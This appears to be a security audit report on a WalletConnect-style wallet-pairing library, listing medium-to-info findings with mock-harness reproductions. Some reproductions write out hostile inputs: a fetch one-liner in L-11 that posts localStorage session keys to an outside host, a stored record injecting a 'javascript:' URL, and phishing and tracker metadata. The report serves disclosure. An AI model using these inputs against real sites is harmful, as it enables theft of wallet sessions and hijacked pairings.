# Leg report: Opus

## What this leg could and could not do

- I read all 21 scoped files in full. I added no files to the tree, edited none, and left none behind (`git status` is clean).
- I had no network and fetched nothing.
- I **did run code**, but only from a scratch directory outside the tree (`/tmp/opus-scratch-leg`), using Node 24 with type stripping. It imported the scoped modules by absolute path. That gave me:
  - **A cipher cross-check.** I compared `seal`/`open` with Node's OpenSSL `chacha20-poly1305` (empty AAD) at lengths 0, 1, 15, 16, 17, 31, 32, 63, 64, 65, 127, 128, 129, 1000, 4096 and 65537, plus 200 all-`0xff` messages. The output was byte-identical every time, and tampered input was rejected.
  - **A mock relay and wallet.** I drove `composeWalletLink` through `connect`, the proposal answer, settle, update, event, disconnect and reload. Findings that say **[reproduced]** came out of that harness, and the observed output is quoted.
- I did not run a browser. The custom elements, EIP-6963 discovery and the `localStorage` adapter were reviewed by reading only.
- `tsconfig.lib.json`, `npm/package.json` and the tests are not in scope, so what `tools/build.ts` packs into `npm/lib/types` could only be judged as far as `build.ts` itself goes.

## Severity scale

| Severity | Meaning |
|---|---|
| **Critical** | Without the user's action, an untrusted party (wallet, relay or provider) can sign or send on the user's behalf, read session traffic, or run script in the page. |
| **High** | An untrusted party can make a request go to a chain or account the page did not name, or run script in the page, with one plausible user action. Or session secrets reach a party outside the user, the dapp and the wallet as a matter of course. |
| **Medium** | Hijacking a pairing is possible for a third party in a realistic position. Or there is integrity or availability damage the page cannot detect: a promise that never settles on a normal path, state the page believes but should not, or an unvalidated read path to a privileged sink that needs a foothold on the origin. |
| **Low** | A real defect with a narrow precondition, limited effect, or one that needs a party who already controls the session. Privacy leaks. |
| **Info** | Hardening, a doc-versus-code mismatch, or an observation the rollup may want for deduplication. |

## Findings

### M-1: The pairing link, with its `symKey`, is sent to third-party HTTPS link services and put on the clipboard (Medium)

- **Where:** `src/core/link.ts:116-118` (the `WALLETS` bases), `src/core/link.ts:376` (`links()`), `src/widgets/index.ts:123` (rendered as `<a href>`), `src/widgets/index.ts:124` (clipboard).
- **What happens:** `links(uri)` builds `https://metamask.app.link/wc?uri=<encoded wc: URI>` and `https://rnbwapp.com/wc?uri=…`. The URI contains `symKey=<64 hex>`, which is the only secret protecting the pairing topic. Tapping either link sends a GET request with the key in the query string to that link service (a deep-link redirect service for `metamask.app.link`) or to the Rainbow web host. From there it can end up in access logs, analytics and redirect chains, and it is also kept in the browser history.
  - `trust://wc?uri=…` gives the key to whichever app has registered the `trust` scheme. On Android that can be any installed app.
  - The "Copy the pairing link" button puts the same key on the system clipboard. Clipboard managers, keyboard apps and OS clipboard sync can read it.
- **Why it matters:** anyone holding `symKey` before the user's wallet answers can publish a `wc_sessionPropose` response with their own `responderPublicKey`. The first answer is taken (`link.ts:280`). They then settle with their own accounts, and the page shows an attacker's address as "your account" until the visitor notices.
- **Window:** the 300 s pairing expiry, while the pairing is unanswered.
- **Reproduction:** on a phone, tap "MetaMask" in `wc44-connect`. The request line `GET /wc?uri=wc%3A<topic>%402%3F…%26symKey%3D<key>` reaches `metamask.app.link`. Any party that logs it can answer `{id:<proposal id>, result:{responderPublicKey:<their X25519>}}` on `<topic>` sealed with `<key>`, then send a `wc_sessionSettle` on the derived topic.

### M-2: Relay JSON-RPC ids lose precision, so calls made in the same millisecond share an id and one never settles. `disconnect()` can hang with the session still live (Medium) [reproduced]

- **Where:** `src/core/link.ts:186`, `id = String(clock.now() * 1000000 + (rid++ % 1000000))`.
- **What happens:**
  - `Date.now() * 1e6` is about 1.8e18, which is above 2^53. The spacing between representable doubles there is 256, so `+ rid` is mostly lost. The harness made 10 consecutive ids in one millisecond and got one distinct value (`'1797532603415000000'`).
  - `calls.set(id, …)` then overwrites the first waiter. The relay's first answer resolves the second waiter, and the second answer finds nothing. The first waiter's timeout does `calls.delete(id)`, which returns false, so it never rejects.
- **Effect:** whichever `rpc()` lost the race never settles.
  - If that call is the `bye()` publish inside `disconnect()` (`link.ts:405`), `drop()` never runs. The session stays live, and the page's `await w.disconnect()` never returns.
  - If it is a request handler's `reply()`, the follow-up (`settle(view())`, `emit('accounts')`) never runs.
- **When it happens:** two calls in one millisecond are ordinary. Examples are a page `request()` in the same task as a wallet event's ack, or two frames delivered back to back (a wallet sending `chainChanged` and `accountsChanged` together).
- **Reproduction [reproduced]:** call `l.disconnect()` and then, in the same tick, `l.request({method:'personal_sign'})`. The relay answers both `irn_publish` frames (they carry the same id). Result: `disconnect: pending  session(): true` after the 15 s relay timeout, still pending after 300 s.

### M-3: If the relay fails the ack for `wc_sessionSettle`, the pairing's `approval` never settles and no `session` event is emitted, although the session is live and saved (Medium) [reproduced]

- **Where:** `src/core/link.ts:308` (`st.pending = null; save(); ends(s); await reply(); settle(view());`).
- **What happens:**
  1. The session is marked settled and `st.pending` is cleared before `await reply()`.
  2. If the relay answers that `irn_publish` with an error, or the socket drops (`rpc` rejects with "relay connection lost"), `request()` throws. `settle()` is never called.
  3. The connect-time expiry timer (`link.ts:364`) checks `st.pending.id === id`, which is now false, so it never rejects the approval either.
- **Effect:** `connect().approval` stays pending forever and `session` is never emitted, while `session()` returns the session. `composeWallet` never sets `rec.via = 'relay'` (`wallet.ts:110`), so after a reload `via()` is null and `resume()` returns `null` for a session that is in fact live (`wallet.ts:143`).
- **Same pattern:** `wc_sessionUpdate` (`link.ts:313`) saves the new accounts and then loses the `accounts` event if the ack fails.
- **Reproduction [reproduced]:** the relay answers `{"id":<publish id>,"error":{"message":"nope"}}` to the `irn_publish` with `tag:1103`. Result: `approval = pending; session() = true`, still pending after 400 s.

### M-4: A stored session is believed without re-checking chain, peer metadata or accounts. A record can send requests to a chain the page never named, and put a `javascript:` URL into the account widget's `href` (Medium) [reproduced]

- **Where:**
  - `src/core/link.ts:145-153` (`stored()` checks only topic and key hex, `chain` and `expiry` as safe integers, `done`, `rk`, and pending id, expiry and priv).
  - `src/core/link.ts:337` (`accountsOf` returns `s.accounts` as stored).
  - `src/core/link.ts:340` (`view` returns `s.peer` and `s.chain` as stored).
  - `src/core/link.ts:387` (`chainId: 'eip155:' + (chain || s.chain)`).
  - `src/widgets/index.ts:153-154` (`img src = icons[0]`, `a href = url`).
- **What happens:** the comment at `link.ts:335` says records are read "through the check again", but only `namespaces` is. `chain` is not checked with `asked()`. `peer.url` and `peer.icons` do not go through `safeUrl`/`safeIcon` again. `accounts` does not go through `ACCOUNT`.
- **How it fails:** a record written by another script on the origin, by an older version of this library with weaker checks, or by a different library using the same `wc44` key is enough:
  - The page's default requests go to an unnamed chain.
  - `wc44-account` renders the wallet name as `<a href="javascript:…" target=_blank>`. Opening a `javascript:` URL in a new tab does nothing in current browsers. A same-tab middle-click or "open link" path, a page that copies `session().wallet.url` into its own markup, or an older engine executes it.
  - Arbitrary strings appear as "the account" and go to the clipboard.
- **Reproduction [reproduced]:** store `{"rk":null,"pending":null,"reqs":{},"session":{"topic":"aa…","key":"bb…","settled":true,"chain":56,"expiry":<future>,"namespaces":{"eip155":{"accounts":["eip155:56:0x11…"]}},"peer":{"url":"javascript:alert(document.domain)","icons":["http://track.example/x.png"]},"accounts":["not-an-address"]}}` with `chains:[1]`.
  - Result: `session()` = `{"accounts":["not-an-address"],"chains":[56],"chain":56,"wallet":{"url":"javascript:alert(document.domain)",…}}`.
  - Then `request({method:'eth_sendTransaction'})` was published with `chainId: "eip155:56"`.

### L-1: A malformed stored `namespaces` makes `session()` throw on every load (Low) [reproduced]

- **Where:** `src/core/link.ts:336`.
- **What happens:** `stored()` does not check `namespaces`, and `eip()` calls `.map` on whatever `eip155.accounts` holds. `wallet.session()`, `resume()` and every widget paint throw `… .map is not a function`. Nothing clears the record, so the page cannot connect until storage is cleared by hand.
- **Reproduction [reproduced]:** a stored settled session with `"namespaces":{"eip155":{"accounts":"oops"}}`.

### L-2: A pairing that expired across a reload leaves its half-open session, and the wallet can still settle it at any later load (Low) [reproduced]

- **Where:** `src/core/link.ts:348-352` (`resume()` clears an expired `pending` but keeps the unsettled `st.session` and subscribes to it) against `src/core/link.ts:364` (the in-memory timer, lost on reload, which would have cleared it).
- **What happens:** the settle path checks only `settling === s.settled` (`link.ts:302`).
- **Effect:** a session the user abandoned appears minutes or days later, and the page gets an unsolicited `session` event. A page that starts no new pairing keeps subscribing to the dead topic on every load.
- **Reproduction [reproduced]:**
  1. Answer the proposal.
  2. Reload.
  3. Advance 10 minutes, so `pairing()` is null.
  4. Deliver `wc_sessionSettle` on the derived topic.

  Result: `settle accepted 10 min after the pairing expired: true session events: 1`.

### L-3: "The wallet's first answer stands" is a check-then-await race, so with concurrent proposal answers the last one wins (Low)

- **Where:** `src/core/link.ts:280-287`.
- **What happens:** `if (p.session) return;` runs before `await crypto.sessionKey(...)` and `await crypto.sha256(...)`. Two `irn_subscription` frames for the pairing topic, each in its own task, both pass the check. The later one overwrites `p.session` and `st.session`, and the first wallet's settle is then ignored on its topic.
- **Precondition:** only someone holding `symKey` (see M-1) can make the second answer. The effect is that a hijacker does not even need to be first, only concurrent.
- **Reproduction:** the relay delivers two valid proposal responses with different `responderPublicKey`s back to back. `st.session.topic` ends as `sha256(K2)`.

### L-4: `wc_sessionUpdate` and `accountsChanged` can leave the page on a chain the session no longer approves, showing accounts the wallet never approved on any of the page's chains (Low) [reproduced]

- **Where:**
  - `src/core/link.ts:311-313` (an update is accepted if it has any CAIP-10 account, on any chain).
  - `src/core/link.ts:324` (a bare `0x…` in `accountsChanged` is accepted without being in `namespaces`).
  - `src/core/link.ts:337-338` (`accountsOf` and `chainsOf` include chains the page did not ask for).
- **What happens:** settle requires an account on an asked chain (`link.ts:304-306`), but update does not.
- **Reproduction [reproduced]:**
  1. Settle with accounts on chains 137, 1 and 56, with `chains:[1,137]`.
  2. Send `wc_sessionUpdate` with only `eip155:56:0x22…`.

  Result: `{"accounts":["0x22…"],"chains":[56],"chain":137}`. The session shows chain 137 while approving only 56, and requests still go to `eip155:137`. A later bare `accountsChanged ["0x33…"]` sets the shown account to `0x33…`.

### L-5: If the relay fails `irn_batchSubscribe`, the socket stays open but unsubscribed, with no retry (Low)

- **Where:** `src/core/link.ts:214`, `225`, `203`.
- **What happens:** `ws = sock` is set before `await rpc('irn_batchSubscribe')`. If that rpc is answered with an error, `opening` rejects, but `ws` stays open (`readyState === 1`). Every later `online()` returns at once without subscribing, and `again()` is never scheduled because nothing closed.
- **Effect:** the session's messages are never delivered for the life of the socket, and `status: 'online'` is never emitted. A relay can refuse service anyway; the defect is that one transient error wedges the client silently.
- **Similar:** a non-iterable `messages` in the `irn_batchFetchMessages` answer (`link.ts:228`) throws after subscribe, with the same result.
- **Reproduction:** on reconnect, the relay replies `{"id":<batchSubscribe id>,"error":{"message":"x"}}`.

### L-6: A provider that never answers wedges `resume()` for the page's lifetime (Low)

- **Where:** `src/core/wallet.ts:142-149` (`resuming ||=` memoizes, and `.finally` runs only on settle) and `src/core/wallet.ts:56-58` (no timeout on `eth_accounts`, `eth_requestAccounts` or `eth_chainId`).
- **What happens:** the comment at `wallet.ts:85-87` itself says a locked wallet "may never answer". If `eth_accounts` hangs, every later `resume()` returns the same promise that never settles. That includes the hub's `visibilitychange` resume and the picker's `#auto`. `connect(id).approval` also never settles.
- **Reproduction:** `rec.via = 'io.example'` is stored, and that provider's `request({method:'eth_accounts'})` returns `new Promise(() => {})`.

### L-7: Browser wallet: a request's `chain` is checked against the cached chain, not the provider's, and a transaction carries no `chainId` (Low)

- **Where:** `src/core/wallet.ts:75-78` and `wallet.ts:54`.
- **What happens:** `s.chain` changes only through `chainChanged`, which the provider emits asynchronously and may not emit at all. `request({method:'eth_sendTransaction', chain:1})` passes while the extension has already moved to another chain and the event has not arrived (or never will), and it is signed on whatever chain the provider is on.
- **Mitigation available:** re-asking `eth_chainId` before a chain-pinned request, or putting `chainId` into the transaction params, would close it. The comment at `wallet.ts:73-74` claims the refusal protects against this, but it only does so when the events are prompt.
- **Reproduction:** the provider answers `eth_chainId` with `0x1` at connect, later switches to `0x38` without emitting `chainChanged`, and the page sends `{method:'eth_sendTransaction', chain:1}`.

### L-8: Wallet-chosen URLs reach `href` and `img src` with a permissive scheme check, and remote icons leak the visitor (Low)

- **Where:** `src/core/link.ts:123`, `129`, `132`, `377`; `src/widgets/index.ts:153`, `154`, `159`.
- **What happens:**
  - `safeUrl` is a denylist (`javascript|data|vbscript|blob|file`). It passes `http:`, `intent:`, `ms-…:` and any custom scheme.
  - `wake()` returns the wallet's `redirect.native`, which is rendered as a same-tab `<a part=wake>` ("Open the wallet to approve"). A wallet (meaning whoever scanned) can send the dapp tab to `https://phish.example/` styled as the wallet, at the moment the visitor expects an approval screen.
  - `safeIcon` passes any `https:` URL. Showing a session or the picker makes the visitor's browser fetch a wallet-chosen host. That contradicts `link.ts:2-3` ("contacts the relay host only").
- **Reproduction:** a `wc_sessionSettle` whose `controller.metadata` is `{"redirect":{"native":"https://phish.example/approve"},"icons":["https://tracker.example/p.png"]}`. The picker fetches the tracker, and while a request is open `wc44-account` shows `<a href="https://phish.example/approve">`.

### L-9: The picker pairs on a phone without being asked, sending the visitor's IP and a persistent identifier to a third-party relay (Low, privacy)

- **Where:** `src/widgets/index.ts:95`, `107-111`; `src/core/link.ts:207-209`; `src/core/jwt.ts:9`.
- **What happens:** on any touch device with no browser wallet, merely scrolling the picker into view calls `connect()`. That generates and keeps an Ed25519 relay key (`st.rk`, kept "across loads" by design), opens a WebSocket to `relay.walletconnect.org`, and publishes a proposal.
- **Effect:** the relay operator learns the visitor's IP, the dapp's `projectId` and a stable `did:key`. That `did:key` links every visit made with a persistent store, without any user action. It also mints a pairing key per page view.
- **Reproduction:** load a page containing `<wc44-connect>` on a phone with no `manual` attribute.

### L-10: The default `localStorage` key is shared across tabs and across both factories, so each writer clobbers the other's whole record (Low)

- **Where:** `src/adapters/store/local.ts:4-5`, `src/core/link.ts:165`, `src/core/wallet.ts:101`.
- **What happens:** each instance holds the state in memory and writes the whole record on every `save()`.
  - Tab A's `connect()` writes `{pending:A, session:null}`. Tab B's next save, for example on a wallet ping, writes B's in-memory state back. When the phone returns to tab A, which reloads (the case this storage exists for), A's pairing is gone.
  - Both tabs also connect with the same `rk`. The jwt comment says the relay "never hands a client its own messages back", and it knows clients by that key, so one tab's messages may be withheld from the other.
  - `createWalletLink` and `createWallet` both default to the `wc44` key but write different schemas. `composeWallet` then reads a link record, finds no `via` or `wc`, and treats it as empty.
- **Reproduction:** open the dapp in two tabs with `createLocalStore()`, pair in tab 1, and let tab 2 receive any relay message before tab 1 reloads.

### L-11: Long-lived secrets are kept as plaintext in page storage (Low)

- **Where:** `src/core/link.ts:165`, `src/core/link.ts:102-103`, `src/adapters/crypto/webcrypto.ts:14`.
- **What happens:** with `createLocalStore`, the relay signing key (PKCS#8), the pairing X25519 private key and the session's symmetric key are in `localStorage`, readable by every script the page runs (analytics, tag managers). Keys are generated `extractable: true` so they can be exported.
- **Effect:** one read of `localStorage['wc44']` gives a script elsewhere the session key. From then on, until expiry (up to a week, extendable), it can publish `wc_sessionRequest`s to the wallet from anywhere and read its answers. That outlives the script's presence on the page.
- **Reproduction:** `fetch('//x', {method:'POST', body: localStorage.wc44})` from any third-party script on the page.

### L-12: Starting a new pairing silently discards a live session (Low)

- **Where:** `src/core/link.ts:360-361`.
- **What happens:** `connect()` sets `st.session = null` without `bye()` and without emitting `disconnect`. The wallet still lists the session as active and the page gets no event.
- **Reproduction:** with a settled relay session, call `link.connect()`. Then `session()` is null, no `disconnect` fires, and no `wc_sessionDelete` is published.

### I-1: Cipher (Info, no defect found)

- **Where:** `src/core/cipher.ts`.
- **Agreement with RFC 8439, checked by reading:**
  - The state constants, key words, `counter` at word 12 and nonce words 13-15 are little-endian.
  - There are 20 rounds (10 double rounds, columns then diagonals), and the input is added back.
  - Encryption starts at counter 1, and the Poly1305 one-time key is the first 32 bytes of block 0.
  - The `r` clamp `0x0ffffffc0ffffffc0ffffffc0fffffff` is correct. Each 16-byte block adds 2^(8·len). Reduction is mod 2^130 − 5, and `s` is added mod 2^128.
  - The MAC input is `ct ‖ pad16(ct) ‖ le64(0) ‖ le64(len(ct))`. With no AAD, `pad16(aad)` is empty, which is correct.
  - The tag is compared without an early exit, and the tag is checked before decryption.
- **Agreement with RFC 8439, checked by running:** byte-identical to OpenSSL at the lengths listed at the top.
- **Zero length:** the MAC covers only the 16-byte length block. That is correct and matches OpenSSL.
- **Block boundaries:** 63, 64, 65, 127, 128 and 129 match.
- **Counter:** `MAX = 2^32 − 1` bytes is 2^26 blocks, far below 32-bit counter wrap, and the 32-bit length write at offset 8 is exact below 2^32. Inbound text is capped at 262144 chars (`link.ts:255`).
- **Nonce:** the code assumes a 12-byte nonce never repeats under a key. The only caller, `encode`, takes `random(12)` from `getRandomValues` (`link.ts:238`). Both sides use random 96-bit nonces under the same key, which is safe for the message volumes involved.
- **Key length:** `block()` reads 32 bytes through a `DataView` on `key.buffer` and does not check `key.length`. Every caller passes a fresh 32-byte `unhex` of a validated 64-hex string, so this holds today. A shorter key that was a subarray of a larger buffer would silently read adjacent bytes.
- **Timing:** Poly1305 is BigInt and not constant-time. The relay can only time whole-message handling, so this is not practically exploitable here.

### I-2: Envelope (Info)

- **Where:** `src/core/envelope.ts:12-13`.
- **What is parsed before authentication:** only the type byte. Any type other than `1` is treated as type 0, so type 2 and junk types parse as type 0. For type 1, the 32-byte sender key at bytes 1-32 is skipped and never used or checked, and the message is opened with the topic key.
- **Short or malformed envelopes:** `open` throws "short message" before the `DataView` on the nonce can be built, and an invalid `atob` throws. Each failure emits `error`.
- **Effect:** nothing unauthenticated reaches state. A relay flood of 256 KB garbage costs one BigInt Poly1305 per frame plus an `error` event and a log repaint. That is a CPU cost, bounded by what the relay already controls.

### I-3: Key agreement (Info)

- **Where:** `src/core/link.ts:283-284`; `src/adapters/crypto/webcrypto.ts:24-28`.
- **What is checked:** the peer key is checked only as 64 lowercase hex characters. A low-order point is caught only if the browser's X25519 `deriveBits` enforces the WebCrypto all-zero-secret rejection. An engine that does not would derive `HKDF(0^32)`, a public constant, making the session readable and forgeable by the relay. There is no library-side check.
- **Key lifetimes:**
  - The pairing private key lives in `st.pending` until settle or expiry.
  - The session key lives in `st.session` until delete or expiry (capped to now + 7 days, and extendable).
  - `rk` is never rotated.

### I-4: Smaller wallet-field and type laxities (Info)

- `link.ts:268` and `link.ts:155`: `m.error.code` is passed through untyped, despite `WalletError.code?: number`. Pages comparing `code === 4001` are fine. Pages doing arithmetic or using it as a key are not.
- `link.ts:319`: `Number(ev.data)` turns `true` into chain 1, `"0x89"` into 137 and `" 1 "` into 1. Only asked and approved chains pass, so this is cosmetic.
- `link.ts:125`: `caip` accepts chain ids up to 16 digits, above `Number.MAX_SAFE_INTEGER`, which are rounded.
- `link.ts:384`: the 51st outstanding request evicts the oldest id, and a later answer to it (possibly a sent transaction's hash) is silently dropped.
- `link.ts:243`: the subscription ack is sent on `ws!` rather than the socket that received the frame.
- `link.ts:332` and `link.ts:349`: each `resume()` (every `visibilitychange`) adds another expiry timer for up to a week. A stored `expiry` beyond 2^31 ms overflows `setTimeout` and fires at once (harmless, because `over()` is re-checked).
- `wallet.ts:54`: every `chainChanged` to a chain the page did not name raises a `wallet_switchEthereumChain` prompt with no user gesture. A provider emitting alternating chains produces a prompt loop.
- `eip6963.ts:16`: the first announcement for an `rdns` wins, so another extension announcing `io.metamask` first is shown as MetaMask.

### I-5: Custom elements and the QR code (Info, no injection found)

- **Markup from strings:** markup is built from a string in exactly two places, `innerHTML: qrSvg(uri)` (`widgets/index.ts:122`) and the constant `COPY` (`widgets/index.ts:148`).
  - `qrSvg` emits only numbers derived from the module matrix (`qr.ts:82-84`). The text never appears in the output.
  - `uri` is built from `st.pending` fields checked by `HEX` and `Number.isSafeInteger` (`link.ts:176`, `147-149`), even when read back from storage.
- **QR size:** text over version 13 (about 300 bytes) throws early, and no wallet-controlled text reaches `qr()`.
- **Wallet- or provider-supplied values:** names, accounts, chain, status and log lines are set with `textContent`. `title` and `href` are set as properties (see M-4 and L-8 for what those `href`s can be).
- **Clipboard:** the copy buttons put the full account (`ACCOUNT`-checked on live paths, unchecked from storage, see M-4) or the full pairing URI (see M-1) on the clipboard.

### I-6: Build (Info)

- **Where:** `tools/build.ts:18-19` and `tools/build.ts:50`.
- **What the script controls:** it refuses any top-level entry in `npm/` other than `lib`, `LICENSE`, `package.json` and `README.md` (dotfiles included). It deletes `npm/lib` before writing, and bundles without source maps and with `legalComments:'none'`, so esbuild output carries no build paths. `npm pack` runs with `--ignore-scripts`.
- **What it does not control:** everything `tsc -p tsconfig.lib.json` emits into `npm/lib/types`. That file is out of scope. If it enables `declarationMap`, `sourceMap`, or includes files beyond `src/`, then `.d.ts.map` files with source paths, or test and tool declarations, are packed. Nothing in `build.ts` checks `npm/lib` contents after the `tsc` step.
- **Also:** `npm pack` still reads the builder's user and global `.npmrc`. That affects the pack, not the tarball contents.
